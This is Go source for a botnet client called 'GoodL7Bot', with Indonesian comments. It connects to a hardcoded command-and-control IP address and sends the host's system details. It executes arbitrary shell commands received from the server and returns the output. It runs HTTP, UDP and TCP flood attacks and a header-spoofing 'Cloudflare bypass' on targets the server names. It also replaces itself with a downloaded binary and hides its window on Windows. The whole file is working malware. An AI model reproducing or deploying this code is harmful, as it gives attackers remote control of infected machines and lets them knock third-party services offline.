package main

import (
	"bytes"
	"crypto/tls"
	"encoding/json"
	"fmt"
	"io"
	"math/rand"
	"net"
	"net/http"
	"net/url"
	"os"
	"os/exec"
	"runtime"
	"strconv"
	"strings"
	"sync"
	"time"
	"syscall"
)

// Config - Edit sesuai C2 Server
const (
	C2ServerIP   = "139.59.99.245" // Ganti dengan IP C2 server
	C2ServerPort = "22"           // Ganti dengan port C2 server
	BotVersion   = "1.0"
	MaxRetries   = 3
)

type BotConfig struct {
	ID         string                 `json:"id"`
	OS         string                 `json:"os"`
	OSVersion  string                 `json:"os_version"`
	Arch       string                 `json:"arch"`
	Power      int                    `json:"power"`
	Version    string                 `json:"version"`
	Hostname   string                 `json:"hostname"`
	CPU        int                    `json:"cpu_cores"`
	RAM        float64                `json:"ram_gb"`
}

type AttackCommand struct {
	Command  string            `json:"command"`
	AttackID string            `json:"attack_id,omitempty"`
	Method   string            `json:"method,omitempty"`
	Target   string            `json:"target,omitempty"`
	Port     int               `json:"port,omitempty"`
	Duration int               `json:"duration,omitempty"`
	Threads  int               `json:"threads,omitempty"`
	Proxies  []string          `json:"proxies,omitempty"`
}

type GoodL7Bot struct {
	config      BotConfig
	running     bool
	attacks     map[string]bool
	attackMutex sync.RWMutex
	conn        net.Conn
	httpClient  *http.Client
}

func NewGoodL7Bot() *GoodL7Bot {
	bot := &GoodL7Bot{
		running: true,
		attacks: make(map[string]bool),
	}
	
	bot.config = bot.getSystemInfo()
	bot.config.ID = bot.generateBotID()
	bot.config.Power = bot.calculatePower()
	bot.config.Version = BotVersion
	
	// Setup HTTP client dengan custom transport
	transport := &http.Transport{
		TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		MaxIdleConns:    100,
		IdleConnTimeout: 90 * time.Second,
	}
	
	bot.httpClient = &http.Client{
		Transport: transport,
		Timeout:   10 * time.Second,
	}
	
	return bot
}

func (b *GoodL7Bot) generateBotID() string {
	hostname, _ := os.Hostname()
	randNum := rand.Intn(9999)
	return fmt.Sprintf("%s_%d_%d", hostname, os.Getpid(), randNum)
}

func (b *GoodL7Bot) getSystemInfo() BotConfig {
	hostname, _ := os.Hostname()
	
	config := BotConfig{
		ID:        "",
		OS:        runtime.GOOS,
		OSVersion: "",
		Arch:      runtime.GOARCH,
		Hostname:  hostname,
		CPU:       runtime.NumCPU(),
	}
	
	// Get OS version
	switch runtime.GOOS {
	case "windows":
		cmd := exec.Command("cmd", "/c", "ver")
		if output, err := cmd.Output(); err == nil {
			config.OSVersion = string(output)
		}
	case "linux":
		cmd := exec.Command("uname", "-r")
		if output, err := cmd.Output(); err == nil {
			config.OSVersion = string(output)
		}
	case "darwin":
		cmd := exec.Command("sw_vers", "-productVersion")
		if output, err := cmd.Output(); err == nil {
			config.OSVersion = string(output)
		}
	}
	
	// Get RAM info (estimasi)
	if runtime.GOOS == "linux" {
		cmd := exec.Command("free", "-g")
		if output, err := cmd.Output(); err == nil {
			lines := strings.Split(string(output), "\n")
			if len(lines) > 1 {
				fields := strings.Fields(lines[1])
				if len(fields) > 1 {
					if ram, err := strconv.ParseFloat(fields[1], 64); err == nil {
						config.RAM = ram
					}
				}
			}
		}
	}
	
	return config
}

func (b *GoodL7Bot) calculatePower() int {
	power := b.config.CPU * 10
	power += int(b.config.RAM) * 5
	
	if power > 100 {
		power = 100
	} else if power < 10 {
		power = 10
	}
	
	return power
}

func (b *GoodL7Bot) connectToC2() error {
	address := fmt.Sprintf("%s:%s", C2ServerIP, C2ServerPort)
	
	// Coba koneksi TCP biasa
	conn, err := net.DialTimeout("tcp", address, 10*time.Second)
	if err != nil {
		return err
	}
	
	b.conn = conn
	
	// Kirim bot info
	botInfo, _ := json.Marshal(b.config)
	message := fmt.Sprintf("BOT_INFO:%s\n", string(botInfo))
	conn.Write([]byte(message))
	
	return nil
}

func (b *GoodL7Bot) handleCommand(command string) {
	// Parse command
	if strings.HasPrefix(command, "CMD:") {
		cmd := strings.TrimPrefix(command, "CMD:")
		b.executeShellCommand(cmd)
		
	} else if strings.HasPrefix(command, "ATTACK:") {
		var attackCmd AttackCommand
		attackData := strings.TrimPrefix(command, "ATTACK:")
		
		if err := json.Unmarshal([]byte(attackData), &attackCmd); err == nil {
			go b.launchAttack(attackCmd)
		}
		
	} else if command == "PING" {
		b.conn.Write([]byte("PONG\n"))
		
	} else if command == "SYSINFO" {
		info, _ := json.Marshal(b.config)
		message := fmt.Sprintf("SYSINFO:%s\n", string(info))
		b.conn.Write([]byte(message))
		
	} else if command == "UPDATE" {
		b.updatePayload()
	}
}

func (b *GoodL7Bot) executeShellCommand(cmd string) {
	var output []byte
	var err error
	
	if strings.HasPrefix(cmd, "!") {
		// Special commands
		switch cmd {
		case "!kill":
			b.running = false
			os.Exit(0)
		case "!restart":
			exec.Command(os.Args[0]).Start()
			os.Exit(0)
		default:
			output = []byte("Unknown special command")
		}
	} else {
		// Regular shell command
		var c *exec.Cmd
		
		if runtime.GOOS == "windows" {
			c = exec.Command("cmd", "/c", cmd)
		} else {
			c = exec.Command("sh", "-c", cmd)
		}
		
		output, err = c.CombinedOutput()
		if err != nil {
			output = []byte(fmt.Sprintf("Error: %v", err))
		}
	}
	
	// Send result back
	result := fmt.Sprintf("CMD_RESULT:%s\n", string(output))
	if len(result) > 500 {
		result = result[:500] + "...\n"
	}
	b.conn.Write([]byte(result))
}

func (b *GoodL7Bot) launchAttack(cmd AttackCommand) {
	b.attackMutex.Lock()
	b.attacks[cmd.AttackID] = true
	b.attackMutex.Unlock()
	
	// Send confirmation
	confirm := fmt.Sprintf("ATTACK_STARTED:%s\n", cmd.AttackID)
	b.conn.Write([]byte(confirm))
	
	// Execute attack based on method
	switch cmd.Method {
	case "HTTP-FLOOD":
		go b.httpFlood(cmd)
	case "UDP-FLOOD":
		go b.udpFlood(cmd)
	case "TCP-SYN":
		go b.tcpSynFlood(cmd)
	case "SLOWLORIS":
		go b.slowloris(cmd)
	case "CF-BYPASS":
		go b.cfBypass(cmd)
	}
	
	// Wait for duration
	time.Sleep(time.Duration(cmd.Duration) * time.Second)
	
	b.attackMutex.Lock()
	delete(b.attacks, cmd.AttackID)
	b.attackMutex.Unlock()
	
	// Send completion
	complete := fmt.Sprintf("ATTACK_COMPLETED:%s\n", cmd.AttackID)
	b.conn.Write([]byte(complete))
}

func (b *GoodL7Bot) httpFlood(cmd AttackCommand) {
	targetURL := fmt.Sprintf("http://%s:%d", cmd.Target, cmd.Port)
	
	for i := 0; i < cmd.Threads; i++ {
		go func() {
			for b.attacks[cmd.AttackID] {
				req, _ := http.NewRequest("GET", targetURL, nil)
				
				// Random headers
				req.Header.Set("User-Agent", b.randomUserAgent())
				req.Header.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8")
				req.Header.Set("Accept-Language", "en-US,en;q=0.5")
				req.Header.Set("Connection", "keep-alive")
				req.Header.Set("Cache-Control", "no-cache")
				req.Header.Set("Pragma", "no-cache")
				req.Header.Set("X-Forwarded-For", b.randomIP())
				
				b.httpClient.Do(req)
				time.Sleep(10 * time.Millisecond)
			}
		}()
	}
}

func (b *GoodL7Bot) udpFlood(cmd AttackCommand) {
	targetAddr := fmt.Sprintf("%s:%d", cmd.Target, cmd.Port)
	
	for i := 0; i < cmd.Threads; i++ {
		go func() {
			conn, err := net.Dial("udp", targetAddr)
			if err != nil {
				return
			}
			defer conn.Close()
			
			packet := make([]byte, 1024)
			rand.Read(packet)
			
			for b.attacks[cmd.AttackID] {
				conn.Write(packet)
				time.Sleep(10 * time.Millisecond)
			}
		}()
	}
}

func (b *GoodL7Bot) tcpSynFlood(cmd AttackCommand) {
	// TCP SYN flood implementation
	for i := 0; i < cmd.Threads; i++ {
		go func() {
			for b.attacks[cmd.AttackID] {
				conn, err := net.DialTimeout("tcp", 
					fmt.Sprintf("%s:%d", cmd.Target, cmd.Port), 
					2*time.Second)
				
				if err == nil {
					conn.Close()
				}
				time.Sleep(50 * time.Millisecond)
			}
		}()
	}
}

func (b *GoodL7Bot) slowloris(cmd AttackCommand) {
	// Slowloris attack implementation
	// Untuk sederhananya, kita gunakan incomplete connections
}

func (b *GoodL7Bot) cfBypass(cmd AttackCommand) {
	// Cloudflare bypass dengan berbagai teknik
	targetURL := fmt.Sprintf("https://%s", cmd.Target)
	
	for i := 0; i < cmd.Threads; i++ {
		go func() {
			for b.attacks[cmd.AttackID] {
				b.makeCFRequest(targetURL)
				time.Sleep(100 * time.Millisecond)
			}
		}()
	}
}

func (b *GoodL7Bot) makeCFRequest(urlStr string) {
	// Custom request untuk bypass Cloudflare
	req, _ := http.NewRequest("GET", urlStr, nil)
	
	// Headers khusus Cloudflare
	req.Header.Set("User-Agent", b.randomUserAgent())
	req.Header.Set("Accept", "text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8")
	req.Header.Set("Accept-Language", "en-US,en;q=0.5")
	req.Header.Set("Accept-Encoding", "gzip, deflate, br")
	req.Header.Set("Connection", "keep-alive")
	req.Header.Set("Upgrade-Insecure-Requests", "1")
	req.Header.Set("Sec-Fetch-Dest", "document")
	req.Header.Set("Sec-Fetch-Mode", "navigate")
	req.Header.Set("Sec-Fetch-Site", "none")
	req.Header.Set("Sec-Fetch-User", "?1")
	req.Header.Set("Cache-Control", "max-age=0")
	
	// Random cookies
	req.Header.Set("Cookie", fmt.Sprintf("cf_clearance=%d", rand.Intn(999999)))
	
	b.httpClient.Do(req)
}

func (b *GoodL7Bot) randomUserAgent() string {
	agents := []string{
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
		"Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
		"Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
		"Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
	}
	
	return agents[rand.Intn(len(agents))]
}

func (b *GoodL7Bot) randomIP() string {
	return fmt.Sprintf("%d.%d.%d.%d",
		rand.Intn(256),
		rand.Intn(256),
		rand.Intn(256),
		rand.Intn(256))
}

func (b *GoodL7Bot) updatePayload() {
	// Implementasi update payload dari C2
	b.conn.Write([]byte("UPDATE_READY\n"))
	
	// Terima file baru
	file, err := os.Create("new_payload.exe")
	if err != nil {
		b.conn.Write([]byte("UPDATE_ERROR:Cannot create file\n"))
		return
	}
	defer file.Close()
	
	// Baca data dari connection
	buffer := make([]byte, 4096)
	for {
		n, err := b.conn.Read(buffer)
		if err != nil || bytes.Contains(buffer[:n], []byte("END_UPDATE")) {
			break
		}
		file.Write(buffer[:n])
	}
	
	b.conn.Write([]byte("UPDATE_COMPLETE\n"))
	
	// Replace dan restart
	os.Rename("new_payload.exe", os.Args[0])
	exec.Command(os.Args[0]).Start()
	os.Exit(0)
}

func (b *GoodL7Bot) start() {
	// Hide pada Windows
	if runtime.GOOS == "windows" {
		hideConsole()
	}
	
	// Main loop
	for b.running {
		// Coba connect ke C2
		if err := b.connectToC2(); err != nil {
			time.Sleep(30 * time.Second)
			continue
		}
		
		// Baca commands dari C2
		buffer := make([]byte, 4096)
		for b.running {
			n, err := b.conn.Read(buffer)
			if err != nil {
				break
			}
			
			commands := strings.Split(string(buffer[:n]), "\n")
			for _, cmd := range commands {
				if cmd != "" {
					go b.handleCommand(strings.TrimSpace(cmd))
				}
			}
		}
		
		b.conn.Close()
		time.Sleep(10 * time.Second)
	}
}

func hideConsole() {
	// Hide console window on Windows
	if runtime.GOOS == "windows" {
		getConsoleWindow := syscall.NewLazyDLL("kernel32.dll").NewProc("GetConsoleWindow")
		showWindow := syscall.NewLazyDLL("user32.dll").NewProc("ShowWindow")
		
		if hwnd, _, _ := getConsoleWindow.Call(); hwnd != 0 {
			showWindow.Call(hwnd, 0) // 0 = SW_HIDE
		}
	}
}

func main() {
	rand.Seed(time.Now().UnixNano())
	
	bot := NewGoodL7Bot()
	bot.start()
}